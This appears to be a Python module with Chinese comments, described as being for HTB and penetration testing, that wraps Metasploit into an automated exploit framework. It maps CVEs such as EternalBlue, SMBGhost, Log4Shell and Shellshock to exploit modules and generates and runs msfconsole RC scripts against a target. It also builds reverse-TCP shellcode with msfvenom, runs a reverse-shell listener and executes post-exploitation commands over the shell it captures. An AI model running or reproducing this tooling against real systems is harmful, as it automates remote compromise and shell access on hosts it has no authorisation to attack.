#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
Metasploit集成 - 真正能拿shell的exploit框架
用于HTB和渗透测试
"""

import asyncio
import logging
import json
import subprocess
import socket
from typing import Dict, List, Optional
from dataclasses import dataclass
import time

logger = logging.getLogger(__name__)


@dataclass
class ExploitResult:
    """Exploit执行结果"""
    success: bool
    exploit_name: str
    target: str
    shell_obtained: bool = False
    session_id: Optional[int] = None
    output: str = ""
    error: str = ""
    commands_executed: List[Dict] = None


class MetasploitIntegration:
    """
    Metasploit集成 - 真正的exploit框架
    支持：
    1. 自动exploit选择
    2. Payload生成
    3. Shell获取
    4. 命令执行
    5. 后渗透
    """
    
    def __init__(self):
        self.msf_path = self._find_metasploit()
        self.sessions = {}
        self.listener_port = 4444
        
    def _find_metasploit(self) -> Optional[str]:
        """查找Metasploit安装路径"""
        try:
            # Windows
            result = subprocess.run(
                ['where', 'msfconsole'],
                capture_output=True,
                text=True,
                timeout=5
            )
            if result.returncode == 0:
                return result.stdout.strip().split('\n')[0]
        except:
            pass
        
        try:
            # Linux/Mac
            result = subprocess.run(
                ['which', 'msfconsole'],
                capture_output=True,
                text=True,
                timeout=5
            )
            if result.returncode == 0:
                return result.stdout.strip()
        except:
            pass
        
        return None
    
    def is_available(self) -> bool:
        """检查Metasploit是否可用"""
        return self.msf_path is not None
    
    async def exploit_with_msf(
        self,
        cve_id: str,
        target: str,
        lhost: str,
        lport: int = 4444
    ) -> ExploitResult:
        """
        使用Metasploit执行exploit
        """
        if not self.is_available():
            return ExploitResult(
                success=False,
                exploit_name=cve_id,
                target=target,
                error="Metasploit未安装"
            )
        
        # 获取exploit模块
        exploit_module = self._get_msf_module(cve_id)
        if not exploit_module:
            return ExploitResult(
                success=False,
                exploit_name=cve_id,
                target=target,
                error=f"未找到{cve_id}的Metasploit模块"
            )
        
        # 生成RC脚本
        rc_script = self._generate_rc_script(
            exploit_module,
            target,
            lhost,
            lport
        )
        
        # 执行exploit
        result = await self._run_msf_exploit(rc_script)
        
        return result
    
    def _get_msf_module(self, cve_id: str) -> Optional[str]:
        """获取CVE对应的Metasploit模块"""
        msf_modules = {
            "CVE-2020-0796": "exploit/windows/smb/cve_2020_0796_smbghost",
            "CVE-2017-0143": "exploit/windows/smb/ms17_010_eternalblue",
            "CVE-2022-26809": "exploit/windows/rpc/cve_2022_26809",
            "CVE-2021-44228": "exploit/multi/http/log4shell_header_injection",
            "CVE-2014-6271": "exploit/multi/http/apache_mod_cgi_bash_env_exec",
        }
        return msf_modules.get(cve_id)
    
    def _generate_rc_script(
        self,
        module: str,
        target: str,
        lhost: str,
        lport: int
    ) -> str:
        """生成Metasploit RC脚本"""
        return f"""
use {module}
set RHOSTS {target}
set LHOST {lhost}
set LPORT {lport}
set ExitOnSession false
exploit -j -z
"""
    
    async def _run_msf_exploit(self, rc_script: str) -> ExploitResult:
        """运行Metasploit exploit"""
        # 保存RC脚本
        rc_file = "temp_exploit.rc"
        with open(rc_file, 'w') as f:
            f.write(rc_script)
        
        try:
            # 运行msfconsole
            process = await asyncio.create_subprocess_exec(
                'msfconsole',
                '-q',
                '-r',
                rc_file,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            
            stdout, stderr = await asyncio.wait_for(
                process.communicate(),
                timeout=60
            )
            
            output = stdout.decode('utf-8', errors='ignore')
            
            # 解析输出
            if 'session' in output.lower() and 'opened' in output.lower():
                return ExploitResult(
                    success=True,
                    exploit_name="Metasploit",
                    target="",
                    shell_obtained=True,
                    output=output
                )
            else:
                return ExploitResult(
                    success=False,
                    exploit_name="Metasploit",
                    target="",
                    output=output,
                    error="未获得shell"
                )
        
        except asyncio.TimeoutError:
            return ExploitResult(
                success=False,
                exploit_name="Metasploit",
                target="",
                error="执行超时"
            )
        except Exception as e:
            return ExploitResult(
                success=False,
                exploit_name="Metasploit",
                target="",
                error=str(e)
            )


class ShellHandler:
    """
    Shell处理器 - 监听反向连接
    """
    
    def __init__(self, lhost: str = "0.0.0.0", lport: int = 4444):
        self.lhost = lhost
        self.lport = lport
        self.shell = None
        self.server = None
        
    async def start_listener(self):
        """启动监听器"""
        self.server = await asyncio.start_server(
            self._handle_connection,
            self.lhost,
            self.lport
        )
        
        logger.info(f"🎧 监听器启动: {self.lhost}:{self.lport}")
        
        async with self.server:
            await self.server.serve_forever()
    
    async def _handle_connection(self, reader, writer):
        """处理反向连接"""
        addr = writer.get_extra_info('peername')
        logger.info(f"✅ 收到连接: {addr}")
        
        self.shell = {
            'reader': reader,
            'writer': writer,
            'addr': addr
        }
        
        # 保持连接
        try:
            while True:
                await asyncio.sleep(1)
        except:
            pass
    
    async def execute_command(self, command: str) -> str:
        """在shell中执行命令"""
        if not self.shell:
            return "错误: 没有活动shell"
        
        try:
            writer = self.shell['writer']
            reader = self.shell['reader']
            
            # 发送命令
            writer.write(f"{command}\n".encode())
            await writer.drain()
            
            # 读取输出
            output = await asyncio.wait_for(
                reader.read(4096),
                timeout=5
            )
            
            return output.decode('utf-8', errors='ignore')
        
        except Exception as e:
            return f"错误: {e}"
    
    def has_shell(self) -> bool:
        """检查是否有活动shell"""
        return self.shell is not None


class PayloadGenerator:
    """
    Payload生成器 - 使用msfvenom
    """
    
    @staticmethod
    async def generate_shellcode(
        payload_type: str,
        lhost: str,
        lport: int,
        format: str = "python"
    ) -> Optional[bytes]:
        """
        生成shellcode
        
        Args:
            payload_type: windows/x64/shell_reverse_tcp, linux/x64/shell_reverse_tcp等
            lhost: 监听IP
            lport: 监听端口
            format: 输出格式 (python, c, raw等)
        """
        try:
            cmd = [
                'msfvenom',
                '-p', payload_type,
                f'LHOST={lhost}',
                f'LPORT={lport}',
                '-f', format
            ]
            
            process = await asyncio.create_subprocess_exec(
                *cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            
            stdout, stderr = await asyncio.wait_for(
                process.communicate(),
                timeout=30
            )
            
            if process.returncode == 0:
                if format == "python":
                    # 解析Python格式的shellcode
                    output = stdout.decode('utf-8')
                    # 提取shellcode
                    import re
                    match = re.search(r'buf\s*=\s*b"([^"]+)"', output)
                    if match:
                        shellcode_str = match.group(1)
                        return shellcode_str.encode().decode('unicode_escape').encode('latin1')
                else:
                    return stdout
            
            return None
        
        except Exception as e:
            logger.error(f"生成shellcode失败: {e}")
            return None


class ExploitFramework:
    """
    完整的Exploit框架
    整合Metasploit、自定义exploit和shell处理
    """
    
    def __init__(self):
        self.msf = MetasploitIntegration()
        self.shell_handler = None
        self.payload_gen = PayloadGenerator()
        
    async def auto_exploit(
        self,
        cve_id: str,
        target: str,
        lhost: str,
        lport: int = 4444,
        use_metasploit: bool = True
    ) -> ExploitResult:
        """
        自动exploit
        
        1. 优先使用Metasploit（如果可用）
        2. 否则使用自定义exploit
        3. 启动shell监听器
        4. 验证shell
        """
        
        # 启动监听器
        logger.info(f"🎧 启动shell监听器: {lhost}:{lport}")
        self.shell_handler = ShellHandler(lhost, lport)
        
        # 在后台启动监听
        asyncio.create_task(self.shell_handler.start_listener())
        await asyncio.sleep(2)  # 等待监听器启动
        
        # 尝试exploit
        if use_metasploit and self.msf.is_available():
            logger.info("🔥 使用Metasploit执行exploit")
            result = await self.msf.exploit_with_msf(
                cve_id, target, lhost, lport
            )
        else:
            logger.info("🔥 使用自定义exploit")
            result = await self._custom_exploit(
                cve_id, target, lhost, lport
            )
        
        # 等待shell连接
        if result.success:
            logger.info("⏳ 等待shell连接...")
            for i in range(10):
                await asyncio.sleep(1)
                if self.shell_handler.has_shell():
                    logger.info("✅ Shell已连接！")
                    result.shell_obtained = True
                    
                    # 验证shell
                    output = await self.shell_handler.execute_command("whoami")
                    result.output += f"\n\n验证shell:\n{output}"
                    break
        
        return result
    
    async def _custom_exploit(
        self,
        cve_id: str,
        target: str,
        lhost: str,
        lport: int
    ) -> ExploitResult:
        """自定义exploit实现"""
        # 这里可以调用之前实现的exploit
        from .real_windows_exploits import get_real_windows_exploits
        
        windows_exploits = get_real_windows_exploits()
        
        if windows_exploits.has_exploits(cve_id):
            # 生成真实shellcode
            shellcode = await self.payload_gen.generate_shellcode(
                "windows/x64/shell_reverse_tcp",
                lhost,
                lport
            )
            
            if shellcode:
                logger.info(f"✅ 生成shellcode: {len(shellcode)} 字节")
            
            # 执行exploit
            options = {
                'lhost': lhost,
                'lport': lport,
                'shellcode': shellcode
            }
            
            result = await windows_exploits.execute_exploit(
                cve_id, 0, target, options
            )
            
            return ExploitResult(
                success=result.success,
                exploit_name=result.exploit_name,
                target=target,
                output=result.output,
                error=result.error
            )
        
        return ExploitResult(
            success=False,
            exploit_name=cve_id,
            target=target,
            error="未找到exploit"
        )
    
    async def post_exploit(self, commands: List[str]) -> Dict:
        """
        后渗透 - 执行命令列表
        """
        if not self.shell_handler or not self.shell_handler.has_shell():
            return {
                'success': False,
                'error': '没有活动shell'
            }
        
        results = []
        for cmd in commands:
            logger.info(f"执行: {cmd}")
            output = await self.shell_handler.execute_command(cmd)
            results.append({
                'command': cmd,
                'output': output
            })
        
        return {
            'success': True,
            'results': results
        }


# 全局实例
_exploit_framework = None


def get_exploit_framework() -> ExploitFramework:
    """获取exploit框架实例"""
    global _exploit_framework
    if _exploit_framework is None:
        _exploit_framework = ExploitFramework()
    return _exploit_framework
